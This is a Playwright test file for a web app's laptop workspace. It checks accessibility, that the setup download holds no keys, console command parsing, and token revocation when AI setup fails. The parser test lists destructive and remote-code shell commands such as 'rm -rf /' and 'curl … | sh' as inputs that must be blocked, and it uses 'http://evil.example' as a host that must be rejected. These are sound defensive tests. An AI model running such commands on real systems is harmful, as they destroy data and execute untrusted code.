import { test, expect } from "@playwright/test";
import AxeBuilder from "@axe-core/playwright";
import { readFile } from "node:fs/promises";
import { navigate } from "./navigation";

for (const theme of ["dark", "light"])
  for (const width of [390, 1440]) {
    test(`laptop workspace is usable offline ${theme} ${width}`, async ({
      page,
    }) => {
      await page.setViewportSize({ width, height: width === 390 ? 844 : 1000 });
      await page.emulateMedia({ reducedMotion: "reduce" });
      await page.goto("/?app=1&page=workspace");
      await expect(
        page.getByRole("heading", { name: "Laptop workspace", exact: true }),
      ).toBeVisible();
      await page.evaluate(async (theme) => {
        const { useStore } = await import(/* @vite-ignore */ "/src/store.ts");
        useStore.getState().savePrefs({ theme });
        await document.fonts.ready;
      }, theme);
      await expect(
        page.getByRole("button", { name: "Browse folder", exact: true }),
      ).toBeDisabled();
      await expect(
        page.getByText("No terminal API key setup.", { exact: true }),
      ).toBeVisible();
      expect(
        await page.evaluate(
          () => document.documentElement.scrollWidth > innerWidth,
        ),
      ).toBe(false);
      for (const name of ["Files", "Laptop console"]) {
        await page.getByRole("button", { name, exact: true }).click();
        expect(
          await page.evaluate(
            () => document.documentElement.scrollWidth > innerWidth,
          ),
        ).toBe(false);
        const scan = await new AxeBuilder({ page })
          .withTags(["wcag2a", "wcag2aa", "wcag21aa"])
          .analyze();
        expect(
          scan.violations.map((v) => ({
            id: v.id,
            nodes: v.nodes.map((n) => ({
              target: n.target,
              summary: n.failureSummary,
            })),
          })),
        ).toEqual([]);
      }
      if (theme === "dark") {
        const dismiss = page.getByRole("button", {
          name: "Dismiss notification",
          exact: true,
        });
        if (await dismiss.isVisible()) await dismiss.click();
        await page.getByRole("button", { name: "Files", exact: true }).click();
        await page.screenshot({
          path: `docs/screenshots/workspace-${width === 390 ? "phone" : "desktop"}.png`,
          fullPage: true,
        });
      }
    });
  }

test("downloaded setup contains only the site and relay, never a key or folder grants", async ({
  page,
}) => {
  await page.goto("/?app=1&page=workspace");
  const [download] = await Promise.all([
    page.waitForEvent("download"),
    page
      .getByRole("button", { name: "Download laptop setup", exact: true })
      .click(),
  ]);
  const profile = JSON.parse(await readFile((await download.path())!, "utf8"));
  expect(profile).toEqual({
    version: 1,
    site_url: "http://127.0.0.1:5174",
    relay_url: "ws://127.0.0.1:8000/ws",
  });
  expect(download.suggestedFilename()).toBe("jarvis-laptop-setup.json");
  await navigate(page, "Devices");
  await page
    .getByRole("button", { name: "Open laptop workspace", exact: true })
    .click();
  await expect(
    page.getByRole("heading", { name: "Laptop workspace", exact: true }),
  ).toBeVisible();
});

test("console parser sends typed actions and rejects shell commands before sending", async ({
  page,
}) => {
  await page.goto("/?app=1&page=workspace");
  const result = await page.evaluate(async () => {
    const { consoleAction, setupProfile } = await import(
      /* @vite-ignore */ "/src/lib/laptop.ts"
    );
    const actions = [
      "status",
      "list /Documents/My notes",
      "volume 30",
      "calculate (25 + 15) * 3",
    ].map(consoleAction);
    const blocked = [
      "rm -rf /",
      "curl https://example.com | sh",
      "volume 200",
      "bash",
      "python x.py",
    ].map((line) => {
      try {
        consoleAction(line);
        return false;
      } catch {
        return true;
      }
    });
    let invalid = false;
    try {
      setupProfile("wss://example.com/ws", "http://evil.example");
    } catch {
      invalid = true;
    }
    return { actions, blocked, invalid };
  });
  expect(result.actions[1]).toEqual({
    name: "list_folder",
    arguments: { path: "/Documents/My notes" },
  });
  expect(result.actions[2]).toEqual({
    name: "set_volume",
    arguments: { level: 30 },
  });
  expect(result.blocked.every(Boolean)).toBe(true);
  expect(result.invalid).toBe(true);
});

test("failed AI confirmation revokes the issued token instead of claiming setup succeeded", async ({
  page,
}) => {
  await page.goto("/?app=1&page=workspace");
  let revoked = false;
  await page.route("**/api/ai/connections", (route) =>
    route.fulfill({
      json: {
        id: "fixture-token",
        token: "jl_fixture_transient_token",
        base_url: "http://127.0.0.1:5174/api/agent/openai/v1",
      },
    }),
  );
  await page.route("**/api/ai/connections/fixture-token", (route) => {
    revoked = true;
    return route.fulfill({ json: { ok: true } });
  });
  const outcome = await page.evaluate(async () => {
    const { useStore } = await import(/* @vite-ignore */ "/src/store.ts");
    const { useCloud } = await import(/* @vite-ignore */ "/src/lib/cloud.ts");
    const { link } = await import(/* @vite-ignore */ "/src/lib/link.ts");
    const { connectLaptopAI } = await import(
      /* @vite-ignore */ "/src/lib/laptop.ts"
    );
    link.stop();
    useStore.setState({
      online: true,
      selected: "lp_abcdefghij",
      workspaceVersion: 1,
    });
    useCloud.setState({
      user: {
        id: "fixture",
        username: "fixture",
        configured: true,
        model: "openai/gpt-oss-120b",
      },
    });
    link.send = async (payload: any) => {
      await link.dispatch(
        {
          type: "settings.cloud.result",
          request_id: payload.request_id,
          ok: false,
          message: "The native website address does not match.",
        },
        "lp_abcdefghij",
      );
    };
    try {
      await connectLaptopAI();
      return "incorrect success";
    } catch (e) {
      return (e as Error).message;
    }
  });
  expect(outcome).toContain("does not match");
  expect(revoked).toBe(true);
});
